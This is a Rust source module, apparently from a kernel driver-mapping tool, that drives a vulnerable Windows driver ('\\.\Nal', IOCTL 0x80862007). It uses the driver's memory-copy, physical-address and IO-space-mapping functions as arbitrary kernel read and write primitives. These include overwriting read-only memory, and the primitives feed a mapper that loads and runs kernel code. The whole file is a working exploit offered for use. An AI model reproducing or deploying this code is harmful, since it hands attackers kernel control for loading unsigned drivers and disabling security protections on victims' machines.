use std::io;
use x86_64::{PhysAddr, VirtAddr};
use crate::driver::{DeviceDriver, WinDriver};
use crate::DriverMap;
use super::new_driver;
use crate::mapper::{TypeOfRw, VulnDriverMap};
use crate::mapper::err::MapErr;
use crate::mapper::execute::ExecuteMode;

#[repr(C)]
#[derive(Clone, Copy, Default)]
pub struct CopyMemoryBufferInfo {
    pub case_number: u64,
    pub reserved: u64,
    pub source: u64,
    pub destination: u64,
    pub length: u64,
}


#[repr(C)]
#[derive(Clone, Copy, Default)]
pub struct GetPhysAddressBufferInfo {
    pub case_number: u64,
    pub reserved: u64,
    pub return_physical_address: u64,
    pub address_to_translate: u64,
}


#[repr(C)]
#[derive(Clone, Copy, Default)]
pub struct MapIoSpaceBufferInfo {
    pub case_number: u64,
    pub reserved: u64,
    pub return_value: u64,
    pub return_virtual_address: u64,
    pub physical_address_to_map: u64,
    pub size: usize,
}


#[repr(C)]
#[derive(Default, Clone, Copy)]
pub struct UnmapIoSpaceBufferInfo {
    pub case_number: u64,
    pub reserved1: u64,
    pub reserved2: u64,
    pub virt_address: u64,
    pub reserved3: u64,
    pub number_of_bytes: usize,
}


pub struct IntelDriver;

const IOCTL1: u32 = 0x80862007;
const SYM_NAME: &str = "\\\\.\\Nal";

impl IntelDriver {
    pub fn mem_virtual_copy(&self, driver: &DeviceDriver, dst: u64, src: u64, size: usize) -> Result<(), io::Error> {
        let mut copy = CopyMemoryBufferInfo::default();
        copy.case_number = 0x33;
        copy.destination = dst;
        copy.source = src;
        copy.length = size as u64;
        driver.ioctl_t(IOCTL1, Some(&mut copy), None::<&mut ()>)?;
        Ok(())
    }

    pub fn read_virtual_memory(&self, driver: &DeviceDriver, addr: VirtAddr, data: &mut [u8]) -> Result<(), io::Error> {
        self.mem_virtual_copy(driver, data.as_mut_ptr() as u64, addr.as_u64(), data.len())
    }

    pub fn write_virtual_memory(&self, driver: &DeviceDriver, addr: VirtAddr, data: &[u8]) -> Result<(), io::Error> {
        self.mem_virtual_copy(driver, addr.as_u64(), data.as_ptr() as u64, data.len())
    }

    pub fn get_physical_addr(&self, driver: &DeviceDriver, va: VirtAddr) -> Result<PhysAddr, io::Error> {
        let mut phys = GetPhysAddressBufferInfo::default();
        phys.case_number = 0x25;
        phys.address_to_translate = va.as_u64();
        driver.ioctl_t(IOCTL1, Some(&mut phys), None::<&mut ()>)?;
        Ok(PhysAddr::new(phys.return_physical_address))
    }

    pub fn map_io(&self, driver: &DeviceDriver, phys: PhysAddr, size: usize) -> Result<VirtAddr, io::Error> {
        let mut map_io = MapIoSpaceBufferInfo::default();
        map_io.case_number = 0x19;
        map_io.physical_address_to_map = phys.as_u64();
        map_io.size = size;
        driver.ioctl_t(IOCTL1, Some(&mut map_io), None::<&mut ()>)?;
        Ok(VirtAddr::new(map_io.return_virtual_address))
    }

    pub fn unmap_io(&self, driver: &DeviceDriver, va: VirtAddr, size: usize) -> Result<(), io::Error> {
        let mut unmap_io = UnmapIoSpaceBufferInfo::default();
        unmap_io.case_number = 0x1A;
        unmap_io.virt_address = va.as_u64();
        unmap_io.number_of_bytes = size;
        driver.ioctl_t(IOCTL1, Some(&mut unmap_io), None::<&mut ()>)?;
        Ok(())
    }

    pub fn write_r_only_virtual_memory(&self, driver: &DeviceDriver, va: VirtAddr, buf: &[u8]) -> Result<(), io::Error> {
        let phys = self.get_physical_addr(driver, va)?;
        let map_io = self.map_io(driver, phys, buf.len())?;
        let write_result = self.write_virtual_memory(driver, map_io, buf);
        self.unmap_io(driver, map_io, buf.len())?;
        write_result
    }

    pub fn new(svc_name: &str, path: &str) -> Result<WinDriver, io::Error> {
        new_driver(SYM_NAME, svc_name, path)
    }
    
    pub fn create_vuln_mapper<'a>(drv_path: String, driver: &'a WinDriver, execute_mode: ExecuteMode<'a, Self>, free_on_drop: bool) -> Result<VulnDriverMap<'a, Self>, MapErr<io::Error>> {
        VulnDriverMap::new(Self, drv_path, driver.device_ctrl(), execute_mode, free_on_drop)
    }
}


impl DriverMap for IntelDriver {
    type E = io::Error;
    fn type_of_rw(&mut self) -> TypeOfRw {
        TypeOfRw::Virtual
    }
    fn read_memory(&mut self, driver: &DeviceDriver, address: u64, buf: &mut [u8]) -> Result<(), Self::E> {
        self.read_virtual_memory(driver, VirtAddr::new(address), buf)
    }

    fn write_memory(&mut self, driver: &DeviceDriver, address: u64, buf: &[u8]) -> Result<(), Self::E> {
        self.write_r_only_virtual_memory(driver, VirtAddr::new(address), buf)
    }
}